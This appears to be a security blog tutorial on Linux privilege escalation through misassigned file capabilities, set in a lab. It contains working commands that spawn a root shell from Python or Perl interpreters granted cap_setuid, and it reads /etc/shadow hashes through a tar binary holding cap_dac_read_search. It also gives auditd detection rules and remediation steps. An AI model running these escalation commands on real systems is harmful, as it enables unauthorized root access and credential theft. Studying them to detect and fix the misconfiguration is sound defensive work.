---
title: "Abusing Linux Capabilities — Privilege Escalation Without the SUID Bit"
date: 2026-12-24
description: "How misassigned file capabilities (cap_setuid, cap_dac_read_search, cap_setgid) enable privilege escalation on Linux, and how to detect and remediate them in a lab environment."
category: privesc
os: [linux]
difficulty: medium
mitre_tactic: TA0004
mitre_technique: T1548
tags: [capabilities, linux, privesc, getcap, setcap, gtfobins, hardening]
status: published
lang: en
lang_original: pt
---

<div class="callout callout-danger">
  <div class="callout-title">☠ AUTHORIZED USE ONLY</div>
  <div class="callout-body">
    Everything below was produced on an isolated, intentionally misconfigured
    lab machine using private IPs and fictitious data. Only run these
    techniques on systems you own or have written permission to test.
  </div>
</div>

## What Are Linux Capabilities?

Historically, the Linux privilege model was binary: a process either ran as `root` (UID 0) and could do anything, or ran as a regular user and could do almost nothing. *Capabilities*, introduced in kernel 2.2, split root's powers into smaller, independent units — for example, `CAP_NET_BIND_SERVICE` allows binding ports below 1024 without being root, and `CAP_SYS_TIME` allows adjusting the system clock.

In theory this reduces the attack surface: a web server can receive only the bind capability and never hold full power. In practice, administrators often grant dangerous capabilities to binaries to "fix" a permission problem without understanding the consequences. A single misplaced capability can be every bit as dangerous as a forgotten SUID bit, which we covered in another post.

> **MITRE ATT&CK:** Maps to [T1548 — Abuse Elevation Control Mechanism](https://attack.mitre.org/techniques/T1548/) under the Privilege Escalation tactic (TA0004).

---

## Lab Setup

To reproduce this safely, use a disposable Linux VM (Ubuntu/Debian) on a NAT or host-only network, with no access to production. The lab machine used here has private IP `10.10.50.20/24` and already holds an unprivileged user shell (`labuser` — EXAMPLE).

```bash
# Confirm you are a regular user (not root)
id
# uid=1000(labuser) gid=1000(labuser) groups=1000(labuser)
```

To build the vulnerable scenario (as the lab "administrator", once):

```bash
# Installs libcap2-bin, which provides getcap/setcap
sudo apt-get install -y libcap2-bin

# INTENTIONALLY insecure configuration for the lab
sudo cp /usr/bin/python3 /usr/local/bin/python3-cap
sudo setcap cap_setuid+ep /usr/local/bin/python3-cap
```

<div class="callout callout-warn">
  <div class="callout-title">⚠ WARNING</div>
  <div class="callout-body">
    Never apply <code>setcap</code> to interpreters (python, perl, ruby) on
    real systems. That is exactly the flaw we are about to exploit.
  </div>
</div>

---

## Step 1 — Enumerating Capabilities

The key command is `getcap`. During an assessment, scan the entire filesystem for binaries that carry assigned capabilities:

```bash
# -r recursive, suppress permission errors
getcap -r / 2>/dev/null
```

Typical lab output:

```text
/usr/bin/ping = cap_net_raw+ep
/usr/local/bin/python3-cap = cap_setuid+ep
/usr/bin/mtr-packet = cap_net_raw+ep
```

The `ping` binary with `cap_net_raw` is expected and benign. What stands out is `python3-cap` with **`cap_setuid+ep`** — a full interpreter authorized to change its own UID. That is a direct path to root.

Understand the notation: the letters after the `+` are the capability *flags*.

| Flag | Meaning |
|---|---|
| `e` | Effective — the capability is active at execution time |
| `p` | Permitted — the process may activate the capability |
| `i` | Inheritable — passed to child processes under certain conditions |

The `+ep` combination is the most immediately exploitable, because the capability is already effective.

---

## Step 2 — Dangerous Capabilities to Look For

Not every capability leads to root. These deserve immediate attention during a pentest:

| Capability | Impact | Abuse path |
|---|---|---|
| `cap_setuid` | Change process UID | `setuid(0)` → root shell |
| `cap_setgid` | Change process GID | Access to privileged groups |
| `cap_dac_read_search` | Bypass read checks | Read `/etc/shadow`, SSH keys |
| `cap_dac_override` | Bypass all DAC checks | Read/write any file |
| `cap_sys_admin` | "Almost root" | Mount, namespaces, many vectors |
| `cap_sys_ptrace` | Attach to processes | Injection into root processes |

---

## Step 3 — Exploiting cap_setuid

With an interpreter carrying `cap_setuid`, the attack is direct: call `setuid(0)` to assume root's UID and then spawn a shell. Techniques like this are publicly catalogued on [GTFOBins](https://gtfobins.github.io/).

```bash
/usr/local/bin/python3-cap -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

Verify the result:

```bash
id
# uid=0(root) gid=1000(labuser) groups=1000(labuser)
```

The `uid=0` confirms elevation. Note the `gid` still belongs to the user — for environments that rely on GID, add `os.setgid(0)` first (also requires `cap_setgid`).

The same principle applies to other interpreters if the lab exposes them:

```bash
# Perl with cap_setuid
perl -e 'use POSIX qw(setuid); setuid(0); exec "/bin/bash";'
```

---

## Step 4 — Exploiting cap_dac_read_search

Not every capability yields a direct shell, but many yield something almost as useful: reading sensitive files. Suppose the lab has a copy binary with this capability:

```bash
# Lab scenario: tar with cap_dac_read_search
getcap /usr/local/bin/tar-cap
# /usr/local/bin/tar-cap = cap_dac_read_search+ep
```

With it, you can archive files that are normally unreadable — for example, the password hashes in `/etc/shadow` — for offline cracking:

```bash
/usr/local/bin/tar-cap cf /tmp/s.tar /etc/shadow
tar xf /tmp/s.tar -C /tmp/
cat /tmp/etc/shadow | head -n 2
```

```text
root:$6$EXAMPLE$abcdefghijklmnop...:19000:0:99999:7:::
labuser:$6$EXAMPLE$0123456789abcd...:19000:0:99999:7:::
```

The hashes above are fictitious (suffix `EXAMPLE`). In an authorized exercise they would be passed to offline analysis with public password-audit tools.

---

## Detection & Mitigation

### Blue team indicators

| Indicator | Source | Suggested rule |
|---|---|---|
| `setcap` executed | auditd | Watch `/usr/sbin/setcap` and the `capset` syscall |
| Interpreter with unexpected UID 0 | EDR / `ps` | `python`/`perl` process with `euid=0` and no legit root parent |
| Binary with cap outside its package | Integrity | `getcap -r /` compared to an approved baseline |
| `/etc/shadow` read by non-root | auditd | Access watch `-w /etc/shadow -p r` |

Example auditd rules:

```bash
# Alert whenever capabilities are set
auditctl -a always,exit -F arch=b64 -S capset -k cap_change

# Monitor reads of the password file
auditctl -w /etc/shadow -p r -k shadow_read
```

### Fixes for administrators

The golden rule: **capabilities should never land on interpreters or generic tools** (python, perl, tar, ruby, node). Prefer granting the capability to a small, dedicated binary, or use `systemd` with `AmbientCapabilities` scoped to a specific service.

```bash
# Audit what exists today
getcap -r / 2>/dev/null

# Remove a dangerous capability
setcap -r /usr/local/bin/python3-cap

# Modern alternative: grant the capability only to the service, via systemd
# [Service]
# AmbientCapabilities=CAP_NET_BIND_SERVICE
# CapabilityBoundingSet=CAP_NET_BIND_SERVICE
```

Add the `getcap -r /` scan to your hardening pipeline and compare it against a baseline. Benchmark tools (CIS) and lab privesc scanners also flag these configurations automatically.

---

## Summary

| Step | Action | Key command |
|---|---|---|
| 1 | Enumerate capabilities | `getcap -r / 2>/dev/null` |
| 2 | Identify dangerous caps | Look for `cap_setuid`, `cap_dac_*` |
| 3 | Elevate via `cap_setuid` | `python3-cap -c 'os.setuid(0)...'` |
| 4 | Read files via `cap_dac_read_search` | `tar-cap cf ... /etc/shadow` |
| Defense | Remove and monitor | `setcap -r`, auditd on `capset` |

<div class="callout callout-danger">
  <div class="callout-title">☠ Legal Notice</div>
  <div class="callout-body">
    This material is strictly educational and intended for security
    professionals working in authorized environments. Using these techniques
    against systems without explicit permission is a crime. KBM Security is not
    responsible for any misuse of this content. Practice only in labs you own.
  </div>
</div>
